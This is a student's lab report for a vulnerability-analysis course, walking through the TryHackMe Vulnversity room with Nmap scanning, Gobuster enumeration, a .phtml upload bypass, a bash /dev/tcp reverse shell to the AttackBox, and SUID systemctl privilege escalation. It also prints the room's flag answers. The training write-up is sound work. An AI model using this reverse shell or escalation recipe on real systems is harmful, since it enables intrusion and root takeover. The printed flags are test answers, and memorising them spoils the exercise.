# VULNVERSITY — PRACTICAL LAB REPORT

| | |
|---|---|
| **Name** | RANIA BATRISYIA BINTI ABDUL RAHIM |
| **Student ID** | 52215125343 |
| **Class** | L01-B04 |
| **Course** | IKB21004 / IKB21403 Vulnerability Analysis |
| **Lab** | Lab 5 – TryHackMe - Vulnversity Walkthrough |

---

## Table of Contents

1. [Introduction](#1-introduction)
2. [Lab Environment](#2-lab-environment)
3. [Step 1 — Deploying the Lab Environment](#3-step-1--deploying-the-lab-environment)
4. [Step 2 — Performing Network Reconnaissance](#4-step-2--performing-network-reconnaissance)
5. [Step 3 — Discovering Hidden Web Directories](#5-step-3--discovering-hidden-web-directories)
6. [Step 4 — Exploiting the Web Server](#6-step-4--exploiting-the-web-server)
7. [Step 5 — Performing Privilege Escalation](#7-step-5--performing-privilege-escalation)
8. [Overall Results](#8-overall-results)
9. [Task Question's Answers](#9-task-questions-answers)
10. [Conclusion](#10-conclusion)
11. [Reference](#11-reference)

---

## 1. Introduction

This practical exercise was conducted using the **Vulnversity** room on the TryHackMe platform. The main objective was to understand how penetration testing techniques can be used to identify vulnerabilities, discover hidden web directories, gain access to a vulnerable web server, and perform privilege escalation on a Linux-based system.

Throughout the exercise, several tools and techniques were used, including **Nmap** for network scanning, **Gobuster** for directory enumeration, a **PHP reverse shell** for gaining remote access, and Linux commands for identifying and exploiting **SUID** permissions.

The practical exercise was completed through two lab sessions because the target machine and AttackBox were assigned new IP addresses after the machine was redeployed.

## 2. Lab Environment

The practical exercise was conducted using the TryHackMe AttackBox and the Vulnversity target machine.

### Session 1

| Item | Value |
|---|---|
| Platform | TryHackMe |
| Room | Vulnversity |
| Target Machine IP | `10.48.169.74` |
| Attacker Machine (AttackBox) IP | `10.48.184.67` |

### Session 2

| Item | Value |
|---|---|
| Platform | TryHackMe |
| Room | Vulnversity |
| Target Machine IP | `10.48.134.4` |
| Attacker Machine (AttackBox) IP | `10.48.183.231` |

**Note on IP Address Changes:** The initial activities were completed during the first lab session. The remaining activities were continued in a follow-up session after the Vulnversity machine was redeployed. As a result, both the target machine and the AttackBox received new IP addresses. These changes occurred because of the new lab session and did not indicate a different target machine.

## 3. Step 1 — Deploying the Lab Environment

The first step was to deploy the Vulnversity machine through the TryHackMe platform. The AttackBox was also launched to provide an environment for conducting the practical activities.

After deployment, the active machine information was checked to identify the IP addresses of both the attacker machine and the target machine. The target machine was successfully started and was ready for the reconnaissance process.

## 4. Step 2 — Performing Network Reconnaissance

### 4.1 Objective

The objective of this step was to gather information about the target machine by identifying its open ports, running services, and service versions. This information helps determine which services may require further investigation.

### 4.2 Tools Used

- Nmap
- TryHackMe AttackBox

### 4.3 Commands Executed

The initial service detection scan was performed using:

```
nmap -sV 10.48.169.74
```

![Nmap service scan](images/01-nmap-service-scan.png)

A more detailed scan was then conducted using:

```
nmap -sC -sV -p- 10.48.169.74
```

![Nmap full scan part 1](images/02-nmap-full-scan-part1.png)
![Nmap full scan part 2](images/03-nmap-full-scan-part2.png)

The Squid proxy service was also investigated separately using:

```
nmap -sV -p 3128 10.48.169.74
```

![Nmap Squid proxy scan](images/04-nmap-squid-scan.png)

### 4.4 Results and Findings

The Nmap scan identified six open TCP ports on the target machine.

| Port | Service | Version / Information |
|---|---|---|
| 21 | FTP | vsftpd 3.0.5 |
| 22 | SSH | OpenSSH 8.2p1 Ubuntu |
| 139 | NetBIOS-SSN | Samba smbd 4.6.2 |
| 445 | Microsoft-DS | Samba smbd 4.6.2 |
| 3128 | HTTP Proxy | Squid HTTP Proxy 4.10 |
| 3333 | HTTP | Apache httpd 2.4.41 (Ubuntu) |

The scan identified the web server running on port 3333. This was particularly important because the web service became the main focus of the subsequent investigation.

The Squid proxy service was identified as version 4.10. Overall, the scan results provided useful information about the services available on the target machine.

### 4.5 Step Summary

The reconnaissance process successfully identified six open ports and their corresponding services. Port 3333 was selected for further investigation because it hosted the target web application.

## 5. Step 3 — Discovering Hidden Web Directories

### 5.1 Objective

The purpose of this step was to discover hidden directories on the target web server. Directory enumeration is useful because some web directories may contain pages or functions that are not directly visible from the main website.

### 5.2 Tool Used

Gobuster was used to perform directory enumeration against the web server.

### 5.3 Commands Executed

First, the Gobuster help command was checked:

```
gobuster --help
```

![Gobuster help part 1](images/05-gobuster-help-part1.png)
![Gobuster help part 2](images/06-gobuster-help-part2.png)

The directory enumeration process was then performed using:

```
gobuster dir -u http://10.48.169.74:3333 -w /usr/share/wordlists/dirbuster/directory-list-1.0.txt
```

![Gobuster directory scan](images/07-gobuster-dir-scan.png)

### 5.4 Results and Findings

Gobuster successfully identified several directories on the target web server.

The discovered directories included:

| Directory | HTTP Status |
|---|---|
| /images/ | 301 |
| /css/ | 301 |
| /js/ | 301 |
| /internal/ | 301 |

Among these results, `/internal/` was the most important directory because it contained an upload form.

The directory was accessed through the browser: `http://10.48.169.74:3333/internal/`

![Upload page found](images/08-upload-page-found.png)

The upload page was successfully displayed. This discovery provided an opportunity to investigate the file upload functionality in the following step.

### 5.5 Step Summary

Gobuster successfully discovered multiple directories, including `/internal/`. The upload form found in this directory became the entry point for investigating the web server.

## 6. Step 4 — Exploiting the Web Server

### 6.1 Objective

The objective of this step was to investigate the file upload functionality and gain remote access to the target web server through a reverse shell. The `/internal/` directory discovered earlier was used to access the upload form.

### 6.2 Identifying an Allowed File Extension

The upload functionality was tested to determine which file extensions were accepted by the web server.

The extensions considered during the exercise included:

- `.php`
- `.php3`
- `.php4`
- `.php5`
- `.phtml`

The `.php` extension was blocked, while `.phtml` was used successfully for the reverse shell payload.

### 6.3 Creating the Reverse Shell Payload

A PHP reverse shell payload was created on the AttackBox and configured to connect back to the attacker's IP address through port 1234.

The following command was used:

```
cat > ~/shell.phtml <<'EOF'
<?php exec("/bin/bash -c 'bash -i >& /dev/tcp/10.48.183.231/1234 0>&1'"); ?>
EOF
```

![Reverse shell payload created](images/09-reverse-shell-payload-created.png)

The payload was saved as `shell.phtml`.

### 6.4 Starting the Netcat Listener

Netcat was used to listen for incoming connections from the target machine. The following command was executed:

```
nc -lvnp 1234
```

![Netcat listener started](images/10-netcat-listener-started.png)

The listener was successfully started and waited for a connection from the target web server.

### 6.5 Uploading and Executing the Payload

The `shell.phtml` file was uploaded through the web server's internal upload form.

![Upload page, session 2](images/11-upload-page-session2.png)

The upload page displayed a success message, confirming that the file had been accepted.

![Upload success message](images/12-upload-success-message.png)

The uploaded payload was then accessed through the browser: `http://10.48.134.4:3333/internal/uploads/shell.phtml`

After the payload was executed, the Netcat listener received a connection from the target machine. The terminal displayed the following information:

```
Connection received on 10.48.134.4
www-data@ip-10-48-134-4:/var/www/html/internal/uploads$
```

![Shell connection received](images/13-shell-connection-received.png)

This confirmed that the reverse shell connection was successful and remote access to the target web server had been established under the `www-data` account.

### 6.6 Retrieving the User Flag

After obtaining access to the target machine, the home directory was investigated to locate the user flag. The following command was executed:

```
cat /home/bill/user.txt
```

![User flag retrieved](images/14-user-flag-retrieved.png)

The user flag was successfully retrieved:

```
8bd7992fbe8a6ad22a63361004cfcebd
```

### 6.7 Step Summary

The web server was successfully compromised through its file upload functionality. The `.phtml` extension allowed the reverse shell payload to be uploaded and executed. A connection was received through Netcat, providing access to the target machine as `www-data`.

The user flag was also successfully retrieved from the `/home/bill/` directory.

## 7. Step 5 — Performing Privilege Escalation

### 7.1 Objective

The objective of this step was to identify files with SUID permissions and use the findings to escalate privileges from the web server account to the root user.

### 7.2 Identifying SUID Files

After obtaining the reverse shell as `www-data`, the system was examined for files with the SUID permission enabled. The following command was executed:

```
find / -user root -perm -4000 -exec ls -ldb {} \; 2>/dev/null
```

![SUID enumeration part 1](images/15-suid-enumeration-part1.png)
![SUID enumeration part 2](images/16-suid-enumeration-part2.png)

This command searched the system for files owned by root that had the SUID permission set.

### 7.3 Identifying the Relevant Binary

From the enumeration results, `/bin/systemctl` stood out because it had the SUID permission enabled and was owned by root. The permission was further checked using:

```
ls -l /bin/systemctl
```

![systemctl permissions](images/17-systemctl-permissions.png)

The output confirmed that the binary had root ownership and the SUID permission.

### 7.4 Exploiting the SUID Misconfiguration

A temporary systemd service file was created to demonstrate the privilege escalation vulnerability.

First, a temporary service filename was generated:

```
TF=$(mktemp).service
```

![Temporary service file created](images/18-temp-service-file-created.png)

The service configuration was then written into the temporary file:

```
echo '[Service]
Type=oneshot
ExecStart=/bin/sh -c "cat /root/root.txt > /tmp/flag.txt && chmod 777 /tmp/flag.txt"
[Install]
WantedBy=multi-user.target' > "$TF"
```

![Service file written](images/19-service-file-written.png)

Next, the service file was linked to the system directory:

```
/bin/systemctl link "$TF"
```

The service was enabled and executed using:

```
/bin/systemctl enable --now "$TF"
```

### 7.5 Retrieving the Root Flag

After the service execution, the temporary flag file was checked using:

```
cat /tmp/flag.txt
```

![Root flag retrieved](images/20-root-flag-retrieved.png)

The root flag was successfully displayed:

```
a58ff8579f0a9270368d33a9966c7fd5
```

This confirmed that the privilege escalation process was successful.

### 7.6 Step Summary

The SUID enumeration process identified `/bin/systemctl` as the binary that stood out. By using the systemd service configuration, the root flag was successfully retrieved from the target machine.

This step demonstrated how incorrectly configured SUID permissions can create security risks and potentially allow an attacker to gain elevated privileges.

## 8. Overall Results

The practical exercise was completed successfully through five main steps.

| Step | Activity | Result |
|---|---|---|
| Step 1 | Deploying the lab environment | Completed |
| Step 2 | Network reconnaissance using Nmap | Completed |
| Step 3 | Discovering directories using Gobuster | Completed |
| Step 4 | Exploiting the web server and retrieving the user flag | Completed |
| Step 5 | SUID enumeration and privilege escalation | Completed |

The final TryHackMe room completion screen confirmed that all activities were completed successfully.

![TryHackMe room deployment screen](images/21-tryhackme-task1-deploy.png)

## 9. Task Question's Answers

### Task 1

![Task 1 answers](images/22-tryhackme-task1-full.png)

### Task 2

![Task 2 answers part 1](images/23-tryhackme-task2-answers-part1.png)
![Task 2 answers part 2](images/24-tryhackme-task2-answers-part2.png)

### Task 3

![Task 3 answers](images/25-tryhackme-task3-answers.png)

### Task 4

![Task 4 answers](images/26-tryhackme-task4-answers.png)

### Task 5

![Task 5 answers](images/27-tryhackme-task5-answers.png)

## 10. Conclusion

In conclusion, the Vulnversity practical exercise provided valuable hands-on experience in understanding the basic stages of penetration testing. The exercise began with network reconnaissance using Nmap to identify open ports and running services, followed by directory enumeration using Gobuster to discover the hidden upload page.

The file upload functionality was then investigated and used to establish a reverse shell connection to the target web server. After gaining access as `www-data`, the user flag was retrieved successfully.

Finally, SUID enumeration revealed a potentially vulnerable `/bin/systemctl` binary. This finding was used to demonstrate privilege escalation and retrieve the root flag.

Overall, this practical exercise improved my understanding of network reconnaissance, web application vulnerabilities, reverse shell connections, Linux file permissions, and privilege escalation. It also highlighted the importance of properly configuring web servers and system permissions to reduce the risk of unauthorised access.

The Vulnversity room was successfully completed, with all five activities marked as completed on the TryHackMe platform.

## 11. Reference

1. TryHackMe – Vulnversity Room: [https://tryhackme.com/room/vulnversity](https://tryhackme.com/room/vulnversity)
